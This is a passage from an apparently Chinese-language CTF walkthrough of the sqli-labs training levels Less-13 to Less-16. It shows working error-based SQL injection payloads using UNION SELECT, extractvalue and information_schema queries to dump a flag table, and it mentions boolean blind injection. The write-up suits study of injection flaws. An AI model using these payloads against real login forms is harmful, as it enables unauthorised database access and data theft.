uname=-1') union select 1,(extractvalue(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_schema='ctftraining' and table_name='flag'))))--+&passwd=123456&submit=Submit
```

![image-20240712224548415](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/image-20240712224548415.png)

获取字段（flag）：

```sql
uname=-1') union select 1,(extractvalue(1,concat(0x7e,(select group_concat(flag) from ctftraining.flag)))) --+&passwd=123456&submit=Submit
```

```sql
uname=-1') union select 1,(extractvalue(1,concat(0x7e,(select reverse(group_concat(flag)) from ctftraining.flag)))) --+&passwd=123456&submit=Submit
//倒读
```

![image-20240712224626560](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/image-20240712224626560.png)

![image-20240712224746999](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/image-20240712224746999.png)

flag{db3db0cf-f2d7-4506-8658-88062c6e44cd}

### Less-14 *Double Injection-double quotes*

闭合的方式变成了`"`，其余不变。

### Less-15

输入正确的用户名和密码：

![image-20240712160203641](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/image-20240712160203641.png)

输入错误的用户名和密码：

![image-20240712160254622](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/image-20240712160254622.png)

页面只返回是否查询成功时，我们可以进行盲注。

#### 布尔盲注

![sqli](https://cdn.jsdelivr.net/gh/xzb666-hub/myblogimage@img/image/sqli.png)

### Less-16

闭合改为`")`，其余不变。
